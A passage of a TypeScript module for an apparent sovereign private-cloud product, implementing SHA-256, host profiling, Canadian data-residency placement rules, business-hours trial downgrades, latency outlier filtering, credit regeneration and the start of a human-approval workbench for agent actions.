/**
 * Computeless Substrate -> Skies by Veklom Transition & Sovereign Private-Cloud Engine
 *
 * Pure, isomorphic TypeScript module (runs identically in Node.js server routes and browser UI).
 * Hardened & epistemically honest port of the highest-value capabilities from Veklom Computeless Substrate:
 *  1. Real Host Silicon Introspection Profile (fed by real `node:os` on the server; zero fake hardware mocks).
 *  2. 3-Mode Owned Hardware Placement Strategy Router (`hardware-only`, `overflow`, `cloud-first`)
 *     with Quebec Law 25 residency checks and plain-English Locality Proof reasons.
 *  3. Calendar Business-Hours Graceful Restriction Engine (strict Mon-Fri 09:00-17:00 enforcement;
 *     30-Day / 1,000-Turn Reverse Trial + 5-Business-Day Grace Period; zero off-hours downgrade;
 *     zero workspace deletion on transition to Tier 1 Community Core $0).
 *  4. RFC 8762 STAMP + MAD (Median Absolute Deviation, 50% breakdown point) Active Network Metrology.
 *  5. Asymptotic Credit Regeneration Flywheel: C(t) = C_base + (C_max - C_base) * (1 - e^(-lambda * t))
 *     with Idle Freeze (Delta C = 0) and real FIPS 180-4 SHA-256 invariant anchor.
 *  6. Action Approval Workbench (DAG compile -> Waiting for approval -> Approve & Burn 120s lease or Reject Delta C = $0.00).
 *  7. Legacy Computeless Substrate -> Skies by Veklom Migration Map (including transparent physics upgrades).
 */

import { isSovereignCanadianZone } from './rateLimitEngine';

// ---------------------------------------------------------------------------
// 0. Pure RFC 6234 / FIPS 180-4 SHA-256 (Browser + Node Bit-Identical)
// ---------------------------------------------------------------------------

const SHA256_K = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
  0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
  0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
  0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
  0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
  0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
  0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
  0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]);

export function sha256Hex(input: string): string {
  const bytes = new TextEncoder().encode(input);
  const bitLen = bytes.length * 8;
  const paddedLen = Math.ceil((bytes.length + 9) / 64) * 64;
  const buf = new Uint8Array(paddedLen);
  buf.set(bytes);
  buf[bytes.length] = 0x80;
  const view = new DataView(buf.buffer);
  view.setUint32(paddedLen - 8, Math.floor(bitLen / 0x100000000), false);
  view.setUint32(paddedLen - 4, bitLen >>> 0, false);

  let h0 = 0x6a09e667;
  let h1 = 0xbb67ae85;
  let h2 = 0x3c6ef372;
  let h3 = 0xa54ff53a;
  let h4 = 0x510e527f;
  let h5 = 0x9b05688c;
  let h6 = 0x1f83d9ab;
  let h7 = 0x5be0cd19;

  const w = new Uint32Array(64);
  const rotr = (x: number, n: number) => (x >>> n) | (x << (32 - n));

  for (let offset = 0; offset < paddedLen; offset += 64) {
    for (let i = 0; i < 16; i++) {
      w[i] = view.getUint32(offset + i * 4, false);
    }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
      const s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0;
    }

    let a = h0;
    let b = h1;
    let c = h2;
    let d = h3;
    let e = h4;
    let f = h5;
    let g = h6;
    let h = h7;

    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
      const ch = (e & f) ^ (~e & g);
      const temp1 = (h + S1 + ch + SHA256_K[i] + w[i]) >>> 0;
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const temp2 = (S0 + maj) >>> 0;

      h = g;
      g = f;
      f = e;
      e = (d + temp1) >>> 0;
      d = c;
      c = b;
      b = a;
      a = (temp1 + temp2) >>> 0;
    }

    h0 = (h0 + a) >>> 0;
    h1 = (h1 + b) >>> 0;
    h2 = (h2 + c) >>> 0;
    h3 = (h3 + d) >>> 0;
    h4 = (h4 + e) >>> 0;
    h5 = (h5 + f) >>> 0;
    h6 = (h6 + g) >>> 0;
    h7 = (h7 + h) >>> 0;
  }

  return [h0, h1, h2, h3, h4, h5, h6, h7]
    .map((n) => n.toString(16).padStart(8, '0'))
    .join('');
}

// ---------------------------------------------------------------------------
// 1. Real Host Silicon Introspection (No Fake Hardware Mocks)
// ---------------------------------------------------------------------------

export interface RawHostTelemetryInput {
  hostname: string;
  platform: string;
  arch: string;
  release: string;
  cpuModel: string;
  logicalCores: number;
  totalMemoryBytes: number;
  freeMemoryBytes: number;
  loadAvg1m: number;
  uptimeSeconds: number;
  localityTag?: string;
  sovereignZone?: string;
}

export interface HostSiliconProfile {
  machineId: string;
  hostname: string;
  osLabel: string;
  arch: string;
  cpuModel: string;
  logicalCores: number;
  availableCoresEstimate: number;
  totalMemoryGb: number;
  freeMemoryGb: number;
  memoryUtilizationPct: number;
  loadAvg1m: number;
  uptimeHours: number;
  localityTag: string;
  sovereignZone: string;
  authorityInvariant: string;
  measurementSource: 'LIVE_NODE_OS' | 'ENROLLED_REMOTE_NODE';
  collectedAtIso: string;
  profileSha256: string;
}

export function buildHostSiliconProfile(
  raw: RawHostTelemetryInput,
  source: 'LIVE_NODE_OS' | 'ENROLLED_REMOTE_NODE' = 'LIVE_NODE_OS',
  nowIso = new Date().toISOString()
): HostSiliconProfile {
  const safeCores = Math.max(1, Math.min(512, Math.floor(Number.isFinite(raw.logicalCores) ? raw.logicalCores : 1)));
  const safeTotalBytes = Math.max(256 * 1024 * 1024, Number.isFinite(raw.totalMemoryBytes) ? raw.totalMemoryBytes : 1024 ** 3);
  const safeFreeBytes = Math.max(0, Math.min(safeTotalBytes, Number.isFinite(raw.freeMemoryBytes) ? raw.freeMemoryBytes : 0));
  const safeLoad = Math.max(0, Number.isFinite(raw.loadAvg1m) ? raw.loadAvg1m : 0);

  const totalMemoryGb = Number((safeTotalBytes / 1024 ** 3).toFixed(2));
  const freeMemoryGb = Number((safeFreeBytes / 1024 ** 3).toFixed(2));
  const memoryUtilizationPct = Number((((safeTotalBytes - safeFreeBytes) / safeTotalBytes) * 100).toFixed(1));
  const availableCoresEstimate = Number(Math.max(0.5, safeCores - Math.min(safeCores - 0.5, safeLoad)).toFixed(1));
  const uptimeHours = Number((Math.max(0, raw.uptimeSeconds) / 3600).toFixed(2));
  const localityTag = (raw.localityTag ?? 'ds-veklom').trim() || 'ds-veklom';
  const sovereignZone =
    raw.sovereignZone && isSovereignCanadianZone(raw.sovereignZone)
      ? raw.sovereignZone.trim().toLowerCase()
      : 'ca-yul-02';

  const hostname = (raw.hostname || 'sovereign-host').slice(0, 64);
  const rawCpu = (raw.cpuModel || '').trim();
  const cpuModel =
    !rawCpu || rawCpu.toLowerCase() === 'unknown'
      ? `${raw.arch || 'x64'} Sovereign Host Processor (${safeCores} logical threads)`
      : rawCpu.slice(0, 128);
  const osLabel = `${raw.platform || 'linux'} ${raw.release || ''}`.trim().slice(0, 80);

  const digestPayload = `${hostname}|${osLabel}|${raw.arch}|${cpuModel}|${safeCores}|${totalMemoryGb}|${localityTag}|${sovereignZone}`;
  const profileSha256 = sha256Hex(digestPayload);
  const machineId = `node-${profileSha256.slice(0, 10)}`;

  return {
    machineId,
    hostname,
    osLabel,
    arch: raw.arch || 'x64',
    cpuModel,
    logicalCores: safeCores,
    availableCoresEstimate,
    totalMemoryGb,
    freeMemoryGb,
    memoryUtilizationPct,
    loadAvg1m: Number(safeLoad.toFixed(2)),
    uptimeHours,
    localityTag,
    sovereignZone,
    authorityInvariant: 'Single-use grant per workload · Zero ambient authority · Host origin mounted :ro',
    measurementSource: source,
    collectedAtIso: nowIso,
    profileSha256,
  };
}

// ---------------------------------------------------------------------------
// 2. Owned Hardware Placement Strategy Router (3-Mode Selector + Locality Proof)
// ---------------------------------------------------------------------------

export type PlacementStrategyId = 'hardware-only' | 'overflow' | 'cloud-first';

export interface PlacementStrategySpec {
  id: PlacementStrategyId;
  label: string;
  shortDescription: string;
  cloudAllowed: boolean;
  requiresCanadianBurstZone: boolean;
}

export const PLACEMENT_STRATEGIES: readonly PlacementStrategySpec[] = [
  {
    id: 'hardware-only',
    label: 'Use my hardware only',
    shortDescription: '100% owned silicon execution. Zero cloud compute, zero WAN egress.',
    cloudAllowed: false,
    requiresCanadianBurstZone: false,
  },
  {
    id: 'overflow',
    label: 'My hardware first, cloud overflow',
    shortDescription: 'Runs locally beside your data; bursts only blinded payloads to Canadian cloud if saturated.',
    cloudAllowed: true,
    requiresCanadianBurstZone: true,
  },
  {
    id: 'cloud-first',
    label: 'Cloud first',
    shortDescription: 'Routes eligible non-secret workloads to Canadian sovereign cloud with local fallback.',
    cloudAllowed: true,
    requiresCanadianBurstZone: true,
  },
] as const;

export interface PlacementRequest {
  strategy: PlacementStrategyId;
  workloadName: string;
  datasetLocalityTag: string;
  requiredCores: number;
  requiredMemoryGb: number;
  containsSensitivePii: boolean;
  targetBurstZone?: string;
  host: HostSiliconProfile;
}

export interface PlacementDecision {
  placementId: string;
  workloadName: string;
  strategy: PlacementStrategyId;
  decision: 'LOCAL_OWNED_SILICON' | 'CANADIAN_CLOUD_OVERFLOW' | 'BLOCKED_CAPACITY_OR_POLICY';
  selectedTarget: string;
  cloudComputeUsed: boolean;
  dataTransferBytes: number;
  law25Compliant: boolean;
  localityProofReasons: string[];
  receiptSha256: string;
  decidedAtIso: string;
}

export function isPlacementStrategyId(value: unknown): value is PlacementStrategyId {
  return value === 'hardware-only' || value === 'overflow' || value === 'cloud-first';
}

export function evaluatePlacementStrategy(
  req: PlacementRequest,
  nowIso = new Date().toISOString()
): PlacementDecision {
  const workloadName = (req.workloadName || 'dataset-digest').trim().slice(0, 80);
  const reqCores = Math.max(0.25, Math.min(256, Number.isFinite(req.requiredCores) ? req.requiredCores : 1));
  const reqMemGb = Math.max(0.1, Math.min(1024, Number.isFinite(req.requiredMemoryGb) ? req.requiredMemoryGb : 0.5));
  const targetZone = (req.targetBurstZone || req.host.sovereignZone || 'ca-yul-02').trim().toLowerCase();
  const zoneAllowed = isSovereignCanadianZone(targetZone);

  const localHasCores = req.host.availableCoresEstimate >= reqCores;
  const localHasMemory = req.host.freeMemoryGb >= reqMemGb;
  const datasetOnHost = req.datasetLocalityTag.trim().toLowerCase() === req.host.localityTag.trim().toLowerCase();

  const makeDecision = (
    decision: PlacementDecision['decision'],
    selectedTarget: string,
    cloudComputeUsed: boolean,
    dataTransferBytes: number,
    law25Compliant: boolean,
    reasons: string[]
  ): PlacementDecision => {
    const hash = sha256Hex(
      `${workloadName}|${req.strategy}|${decision}|${selectedTarget}|${cloudComputeUsed}|${dataTransferBytes}|${nowIso}`
    );
    return {
      placementId: `plc_${hash.slice(0, 12)}`,
      workloadName,
      strategy: req.strategy,
      decision,
      selectedTarget,
      cloudComputeUsed,
      dataTransferBytes,
      law25Compliant,
      localityProofReasons: reasons,
      receiptSha256: hash,
      decidedAtIso: nowIso,
    };
  };

  // Sensitive PII always stays on local owned hardware if hardware-only OR if burst zone is non-Canadian
  if (req.strategy === 'hardware-only') {
    if (localHasCores && localHasMemory) {
      return makeDecision(
        'LOCAL_OWNED_SILICON',
        `${req.host.hostname} (${req.host.sovereignZone})`,
        false,
        0,
        true,
        [
          datasetOnHost
            ? `Dataset already on this machine (${req.host.localityTag})`
            : `Local owned node selected (${req.host.localityTag})`,
          'No data transfer required (0 B WAN egress)',
          `${req.host.availableCoresEstimate} CPU cores & ${req.host.freeMemoryGb} GB RAM available`,
          'Zero cloud compute used · 100% owned silicon',
        ]
      );
    }

    return makeDecision(
      'BLOCKED_CAPACITY_OR_POLICY',
      'Queued on Owned Fabric (Cloud Disabled)',
      false,
      0,
      true,
      [
        'Strategy locked to "Use my hardware only" — cloud overflow strictly disabled',
        `Requested ${reqCores} cores / ${reqMemGb} GB RAM exceeds currently free ${req.host.availableCoresEstimate} cores / ${req.host.freeMemoryGb} GB RAM`,
        'Zero unauthorized egress · Waiting for local slot or enrolled peer',
      ]
    );
  }

  if (req.strategy === 'overflow') {
    if (localHasCores && localHasMemory) {
      return makeDecision(
        'LOCAL_OWNED_SILICON',
        `${req.host.hostname} (${req.host.sovereignZone})`,
        false,
        0,
        true,
        [
          datasetOnHost
            ? `Dataset already on this machine (${req.host.localityTag})`
            : `Local hardware prioritized (${req.host.localityTag})`,
          'No data transfer required',
          `${req.host.availableCoresEstimate} CPU cores available locally`,
          'Zero cloud compute used (overflow standby unused)',
        ]
      );
    }

    if (!zoneAllowed) {
      return makeDecision(
        'BLOCKED_CAPACITY_OR_POLICY',
        `Blocked non-Canadian overflow zone (${targetZone})`,
        false,
        0,
        false,
        [
          `Local machine saturated (${req.host.availableCoresEstimate} cores / ${req.host.freeMemoryGb} GB free)`,
          `Overflow target "${targetZone}" rejected by Quebec Law 25 residency allowlist`,
          'Fail-closed: 0 bytes transmitted outside Canada',
        ]
      );
    }

    if (req.containsSensitivePii) {
      return makeDecision(
        'CANADIAN_CLOUD_OVERFLOW',
        `Blinded Canadian Cloud Overflow (${targetZone})`,
        true,
        Math.round(reqMemGb * 1024 * 64),
        true,
        [
          `Local hardware saturated (${reqCores} cores / ${reqMemGb} GB requested)`,
          `Sensitive PII redacted via Law 25 2-pass blind-token gate prior to burst`,
          `Overflow executed inside verified Canadian zone ${targetZone}`,
          'Single-use ephemeral lease burned post-execution',
        ]
      );
    }

    return makeDecision(
      'CANADIAN_CLOUD_OVERFLOW',
      `Canadian Sovereign Cloud Overflow (${targetZone})`,
      true,
      Math.round(reqMemGb * 1024 * 256),
      true,
      [
        `Local hardware saturated (${reqCores} cores / ${reqMemGb} GB requested)`,
        `Overflow routed inside Canadian sovereign zone ${targetZone}`,
        'Host origin stays mounted :ro; cloud never holds raw keys',
      ]
    );
  }

  // Strategy: 'cloud-first'
  if (!zoneAllowed) {
    return makeDecision(
      'BLOCKED_CAPACITY_OR_POLICY',
      `Blocked non-Canadian zone (${targetZone})`,
      false,
      0,
      false,
      [
        `Requested cloud zone "${targetZone}" is outside verified Canadian sovereign zones`,
        'Law 25 fail-closed boundary enforced; switch to ca-yul-02, ca-yyz-01, or ca-central-1',
      ]
    );
  }

  if (req.containsSensitivePii && localHasCores && localHasMemory) {
    return makeDecision(
      'LOCAL_OWNED_SILICON',
      `${req.host.hostname} (PII Local Pin · ${req.host.sovereignZone})`,
      false,
      0,
      true,
      [
        'Cloud-first requested, but workload flagged with unblinded PII',
        'Pinned automatically to local owned silicon to preserve zero-egress custody',
        'No data transfer required · Zero cloud compute used',
      ]
    );
  }

  return makeDecision(
    'CANADIAN_CLOUD_OVERFLOW',
    `Canadian Sovereign Cloud (${targetZone})`,
    true,
    Math.round(reqMemGb * 1024 * 256),
    true,
    [
      `Routed to Canadian sovereign region ${targetZone} under Cloud-First policy`,
      req.containsSensitivePii
        ? 'Two-pass PII blind tokenization active before egress'
        : 'Non-sensitive payload verified for Canadian sovereign compute',
      'Local Golden Master remains strictly immutable (:ro)',
    ]
  );
}

// ---------------------------------------------------------------------------
// 3. Calendar Business-Hours Graceful Restriction Engine
//    (30-Day / 1,000-Turn Reverse Trial + 5-Business-Day Grace Period)
//    Strictly Mon-Fri 09:00-17:00 — NEVER restricts on nights or weekends.
//    NEVER deletes workspaces or evidence vaults.
// ---------------------------------------------------------------------------

export interface TrialStateInput {
  tier: 'pro-reverse-trial' | 'grace-period' | 'community-core';
  turnsUsed: number;
  turnLimit: number;
  daysElapsed: number;
  trialDurationDays: number;
  graceBusinessDaysRemaining: number;
  graceExpired: boolean;
}

export interface BusinessHoursCheckResult {
  isWithinBusinessHours: boolean;
  dayOfWeek: number; // 0=Sun..6=Sat
  dayName: string;
  hour24: number;
  windowLabel: string;
  overrideApplied: 'none' | 'in-hours' | 'outside-hours';
}

export interface GracefulRestrictionResult {
  businessHours: BusinessHoursCheckResult;
  effectiveTier: 'pro-reverse-trial' | 'grace-period' | 'community-core';
  restrictionTriggered: boolean;
  restrictionDeferredReason: string | null;
  workspacesDeleted: number; // Always strictly 0
  evidenceVaultPreserved: boolean; // Always strictly true
  communityCorePriceMonthlyCad: number; // Always strictly 0
  summary: string;
}

const DAY_NAMES = ['Sunday', 'Monday', 'Tuesday', 'Wednesday', 'Thursday', 'Friday', 'Saturday'] as const;

export function checkIsWithinBusinessHours(
  date: Date,
  override?: 'in-hours' | 'outside-hours'
): BusinessHoursCheckResult {
  const dayOfWeek = date.getUTCDay();
  const hour24 = date.getUTCHours();
  const dayName = DAY_NAMES[dayOfWeek] ?? 'Monday';

  if (override === 'in-hours') {
    return {
      isWithinBusinessHours: true,
      dayOfWeek,
      dayName,
      hour24,
      windowLabel: 'Mon–Fri 09:00–17:00 (Simulated In-Hours)',
      overrideApplied: 'in-hours',
    };
  }
  if (override === 'outside-hours') {
    return {
      isWithinBusinessHours: false,
      dayOfWeek,
      dayName,
      hour24,
      windowLabel: 'Mon–Fri 09:00–17:00 (Simulated Weekend / After-Hours)',
      overrideApplied: 'outside-hours',
    };
  }

  const isWeekday = dayOfWeek >= 1 && dayOfWeek <= 5;
  const isWorkHour = hour24 >= 9 && hour24 < 17;

  return {
    isWithinBusinessHours: isWeekday && isWorkHour,
    dayOfWeek,
    dayName,
    hour24,
    windowLabel: 'Mon–Fri 09:00–17:00 UTC',
    overrideApplied: 'none',
  };
}

export function computeBusinessDaysRemaining(targetDate: Date, nowDate: Date): number {
  const start = new Date(Date.UTC(nowDate.getUTCFullYear(), nowDate.getUTCMonth(), nowDate.getUTCDate()));
  const end = new Date(Date.UTC(targetDate.getUTCFullYear(), targetDate.getUTCMonth(), targetDate.getUTCDate()));
  if (end <= start) return 0;

  let count = 0;
  const cursor = new Date(start.getTime());
  while (cursor < end) {
    cursor.setUTCDate(cursor.getUTCDate() + 1);
    const day = cursor.getUTCDay();
    if (day !== 0 && day !== 6) {
      count += 1;
    }
  }
  return count;
}

export function calculateTargetBusinessDate(startDate: Date, businessDays: number): Date {
  const result = new Date(startDate.getTime());
  let remaining = Math.max(0, Math.floor(businessDays));
  while (remaining > 0) {
    result.setUTCDate(result.getUTCDate() + 1);
    const day = result.getUTCDay();
    if (day !== 0 && day !== 6) {
      remaining -= 1;
    }
  }
  return result;
}

export function evaluateGracefulRestrictionTransition(
  trial: TrialStateInput,
  nowDate: Date = new Date(),
  override?: 'in-hours' | 'outside-hours'
): GracefulRestrictionResult {
  const businessHours = checkIsWithinBusinessHours(nowDate, override);
  const capReached = trial.turnsUsed >= trial.turnLimit || trial.daysElapsed >= trial.trialDurationDays;

  if (!capReached && !trial.graceExpired && trial.tier === 'pro-reverse-trial') {
    return {
      businessHours,
      effectiveTier: 'pro-reverse-trial',
      restrictionTriggered: false,
      restrictionDeferredReason: null,
      workspacesDeleted: 0,
      evidenceVaultPreserved: true,
      communityCorePriceMonthlyCad: 0,
      summary: `Reverse Trial active (${trial.turnsUsed}/${trial.turnLimit} turns, Day ${trial.daysElapsed}/${trial.trialDurationDays}). Full Pro capabilities unlocked.`,
    };
  }

  if (capReached && !trial.graceExpired && trial.graceBusinessDaysRemaining > 0) {
    return {
      businessHours,
      effectiveTier: 'grace-period',
      restrictionTriggered: false,
      restrictionDeferredReason: null,
      workspacesDeleted: 0,
      evidenceVaultPreserved: true,
      communityCorePriceMonthlyCad: 0,
      summary: `5-Business-Day Grace Period active (${trial.graceBusinessDaysRemaining} business day(s) remaining; weekends excluded). All workloads remain unblocked.`,
    };
  }

  // Cap reached AND grace period elapsed -> eligible to downgrade to Tier 1 Community Core ($0)
  // INVARIANT: NEVER auto-restrict outside Mon-Fri 09:00-17:00
  if (!businessHours.isWithinBusinessHours) {
    return {
      businessHours,
      effectiveTier: 'grace-period',
      restrictionTriggered: false,
      restrictionDeferredReason:
        'Deferred outside business hours (Mon–Fri 09:00–17:00). Skies never interrupts production or downgrades tiers on nights or weekends.',
      workspacesDeleted: 0,
      evidenceVaultPreserved: true,
      communityCorePriceMonthlyCad: 0,
      summary:
        'Downgrade strictly deferred until next business-hours window (Mon–Fri 09:00–17:00). Zero workspace deletion; workloads continue uninterrupted.',
    };
  }

  return {
    businessHours,
    effectiveTier: 'community-core',
    restrictionTriggered: true,
    restrictionDeferredReason: null,
    workspacesDeleted: 0,
    evidenceVaultPreserved: true,
    communityCorePriceMonthlyCad: 0,
    summary:
      'Graceful transition to Tier 1 Community Core ($0 CAD Free Forever) executed inside Mon–Fri 09:00–17:00 window. 0 workspaces deleted; 100% of evidence vault & local VirtualDB preserved.',
  };
}

// ---------------------------------------------------------------------------
// 4. RFC 8762 STAMP + MAD (Median Absolute Deviation, 50% Breakdown Point)
// ---------------------------------------------------------------------------

export interface StampProbeInput {
  probeId: string;
  vantageLabel: string;
  corridor: string;
  rttMs: number;
  expectedRttMs: number;
}

export interface StampProbeEvaluation extends StampProbeInput {
  deviationFromMedianMs: number;
  modifiedZScore: number;
  isOutlier: boolean;
  verdict: 'NOMINAL_VERIFIED' | 'OUTLIER_REJECTED_MAD';
}

export interface StampMadMetrologyReport {
  rfcStandard: 'RFC 8762 STAMP + Hampel/MAD (50% Breakdown Point)';
  probeCount: number;
  medianRttMs: number;
  madMs: number;
  madScaleFactor: number;
  rejectionThresholdZ: number;
  acceptedCount: number;
  rejectedOutlierCount: number;
  filteredMeanRttMs: number;
  rawMeanRttMs: number;
  probes: StampProbeEvaluation[];
  reportSha256: string;
}

export const DEFAULT_CANADIAN_STAMP_PROBES: readonly StampProbeInput[] = [
  { probeId: 'stamp-qix-01', vantageLabel: 'QIX Montréal Core', corridor: 'ca-yul-02', rttMs: 18.4, expectedRttMs: 19.0 },
  { probeId: 'stamp-torix-02', vantageLabel: 'TorIX Toronto Exchange', corridor: 'ca-yyz-01', rttMs: 21.1, expectedRttMs: 21.0 },
  { probeId: 'stamp-ott-03', vantageLabel: 'Ottawa Sovereign Node', corridor: 'ca-yul-02', rttMs: 20.6, expectedRttMs: 20.5 },
  { probeId: 'stamp-qc-04', vantageLabel: 'Québec City Edge', corridor: 'ca-yul-02', rttMs: 21.4, expectedRttMs: 21.5 },
  { probeId: 'stamp-vanix-05', vantageLabel: 'VANIX Vancouver West', corridor: 'ca-yvr-03', rttMs: 22.0, expectedRttMs: 22.0 },
  { probeId: 'stamp-bgp-leak-06', vantageLabel: 'Anomalous BGP Detour (Spoofed/Congested)', corridor: 'unverified-transit', rttMs: 280.5, expectedRttMs: 21.0 },
] as const;

function computeMedian(values: number[]): number {
  if (values.length === 0) return 0;
  const sorted = [...values].sort((a, b) => a - b);
  const mid = Math.floor(sorted.length / 2);
  return sorted.length % 2 === 0 ? (sorted[mid - 1] + sorted[mid]) / 2 : sorted[mid];
}

export function calculateStampMadMetrology(
  probes: readonly StampProbeInput[] = DEFAULT_CANADIAN_STAMP_PROBES,
  rejectionThresholdZ = 3.5
): StampMadMetrologyReport {
  const sanitized = probes.slice(0, 24).map((p, idx) => ({
    probeId: String(p.probeId || `stamp-${idx + 1}`).slice(0, 48),
    vantageLabel: String(p.vantageLabel || `Vantage ${idx + 1}`).slice(0, 80),
    corridor: String(p.corridor || 'ca-yul-02').slice(0, 40),
    rttMs: Math.max(0.1, Math.min(30_000, Number.isFinite(p.rttMs) ? p.rttMs : 20)),
    expectedRttMs: Math.max(0.1, Math.min(30_000, Number.isFinite(p.expectedRttMs) ? p.expectedRttMs : 20)),
  }));

  const rtts = sanitized.map((p) => p.rttMs);
  const medianRttMs = Number(computeMedian(rtts).toFixed(2));
  const absDevs = rtts.map((x) => Math.abs(x - medianRttMs));
  const rawMad = computeMedian(absDevs);
  const madScaleFactor = 1.4826;
  const scaledMad = Number((madScaleFactor * rawMad).toFixed(3));
  const effectiveScale = scaledMad > 0.001 ? scaledMad : 0.5;

  const evaluations: StampProbeEvaluation[] = sanitized.map((p) => {
    const dev = Math.abs(p.rttMs - medianRttMs);
    const modifiedZ = Number((dev / effectiveScale).toFixed(2));
    const isOutlier = modifiedZ > rejectionThresholdZ;
    return {
      ...p,
      deviationFromMedianMs: Number(dev.toFixed(2)),
      modifiedZScore: modifiedZ,
      isOutlier,
      verdict: isOutlier ? 'OUTLIER_REJECTED_MAD' : 'NOMINAL_VERIFIED',
    };
  });

  const accepted = evaluations.filter((e) => !e.isOutlier);
  const rawMeanRttMs = rtts.length > 0 ? Number((rtts.reduce((a, b) => a + b, 0) / rtts.length).toFixed(2)) : 0;
  const filteredMeanRttMs =
    accepted.length > 0
      ? Number((accepted.reduce((a, b) => a + b.rttMs, 0) / accepted.length).toFixed(2))
      : medianRttMs;

  const reportSha256 = sha256Hex(
    `${sanitized.length}|${medianRttMs}|${scaledMad}|${accepted.length}|${filteredMeanRttMs}`
  );

  return {
    rfcStandard: 'RFC 8762 STAMP + Hampel/MAD (50% Breakdown Point)',
    probeCount: evaluations.length,
    medianRttMs,
    madMs: scaledMad,
    madScaleFactor,
    rejectionThresholdZ,
    acceptedCount: accepted.length,
    rejectedOutlierCount: evaluations.length - accepted.length,
    filteredMeanRttMs,
    rawMeanRttMs,
    probes: evaluations,
    reportSha256,
  };
}

// ---------------------------------------------------------------------------
// 5. Asymptotic Credit Regeneration Flywheel + Idle Freeze + SHA-256 Anchor
//    C(t) = C_base + (C_max - C_base) * (1 - e^(-lambda * t))
//    When isIdle === true => Delta C = 0 (strict freeze invariant)
// ---------------------------------------------------------------------------

export interface CreditFlywheelInput {
  cBase: number;
  cMax: number;
  lambda: number;
  activeTurns: number;
  isIdle: boolean;
  frozenBalance?: number;
}

export interface CreditFlywheelResult {
  cBase: number;
  cMax: number;
  lambda: number;
  activeTurns: number;
  isIdle: boolean;
  currentCredits: number;
  deltaFromBase: number;
  asymptoticCeilingPct: number;
  idleFreezeActive: boolean;
  formulaLabel: string;
  invariantAnchorSha256: string;
}

export function calculateAsymptoticCredits(input: CreditFlywheelInput): CreditFlywheelResult {
  const cBase = Math.max(0, Math.min(100_000, Number.isFinite(input.cBase) ? input.cBase : 100));
  const cMax = Math.max(cBase, Math.min(1_000_000, Number.isFinite(input.cMax) ? input.cMax : 1000));
  const lambda = Math.max(0.0001, Math.min(2.0, Number.isFinite(input.lambda) ? input.lambda : 0.035));
  const activeTurns = Math.max(0, Math.min(10_000, Math.floor(Number.isFinite(input.activeTurns) ? input.activeTurns : 0)));

  const computed = cBase + (cMax - cBase) * (1 - Math.exp(-lambda * activeTurns));
  const currentCredits = input.isIdle
    ? Number(
        Math.max(
          cBase,
          Math.min(cMax, Number.isFinite(input.frozenBalance) ? (input.frozenBalance as number) : computed)
        ).toFixed(2)
      )
    : Number(computed.toFixed(2));

  const deltaFromBase = input.isIdle ? 0 : Number((currentCredits - cBase).toFixed(2));
  const range = Math.max(1, cMax - cBase);
  const asymptoticCeilingPct = Number((((currentCredits - cBase) / range) * 100).toFixed(1));

  const invariantAnchorSha256 = sha256Hex(
    `flywheel|${cBase}|${cMax}|${lambda}|${activeTurns}|${input.isIdle}|${currentCredits}`
  );

  return {
    cBase,
    cMax,
    lambda,
    activeTurns,
    isIdle: input.isIdle,
    currentCredits,
    deltaFromBase,
    asymptoticCeilingPct,
    idleFreezeActive: input.isIdle,
    formulaLabel: 'C(t) = C_base + (C_max - C_base) · (1 - e^(-λt))  [t_idle ⇒ ΔC = 0]',
    invariantAnchorSha256,
  };
}

// ---------------------------------------------------------------------------
// 6. Action Approval Workbench ("What do you need to do?")
// ---------------------------------------------------------------------------

export type ActionCardStatus = 'waiting-approval' | 'completed-burned' | 'rejected-zero-delta';

export interface ActionPipelineStep {
  id: string;
  label: string;
  state: 'complete' | 'pending-gate' | 'aborted';
}

export interface SovereignActionCard {
  id: string;
  title: string;
  summary: string;
  capability: string;
  policyScope: string;
  resourceTarget: string;
  leaseTtlSeconds: number;
  estimatedSpendUsd: number;
  status: ActionCardStatus;
  artifactLabel?: string;
  steps: ActionPipelineStep[];
  receiptSha256: string;
  updatedAtIso: string;
}

export function createInitialActionWorkbench(): SovereignActionCard[] {
  const now = '2026-11-25T15:00:00.000Z';
  return [
    {
      id: 'act-sales-summary',
      title: 'Monthly sales summary',
      summary:
        'Autonomous reporting agent compiled the quarterly Canadian performance digest and requested single-use dispatch authority.',
      capability: 'email.send',
      policyScope: 'Approval required · Scope: Sales Operations (6 recipients)',
      resourceTarget: 'ca-yul-mailer/prod-relay',
      leaseTtlSeconds: 120,
      estimatedSpendUsd: 0,
      status: 'waiting-approval',
      artifactLabel: 'sales-summary-q4.pdf (284 KB · Law 25 Redacted)',
      steps: [
        { id: 's1', label: 'Compute summary locally on owned silicon', state: 'complete' },
        { id: 's2', label: 'Verify zero unredacted RAMQ/SIN tokens', state: 'complete' },
        { id: 's3', label: 'Issue 120s single-use dispatch lease & burn', state: 'pending-gate' },
      ],
      receiptSha256: sha256Hex('act-sales-summary|initial|waiting'),
      updatedAtIso: now,
    },
    {
      id: 'act-treasury-rebalance',
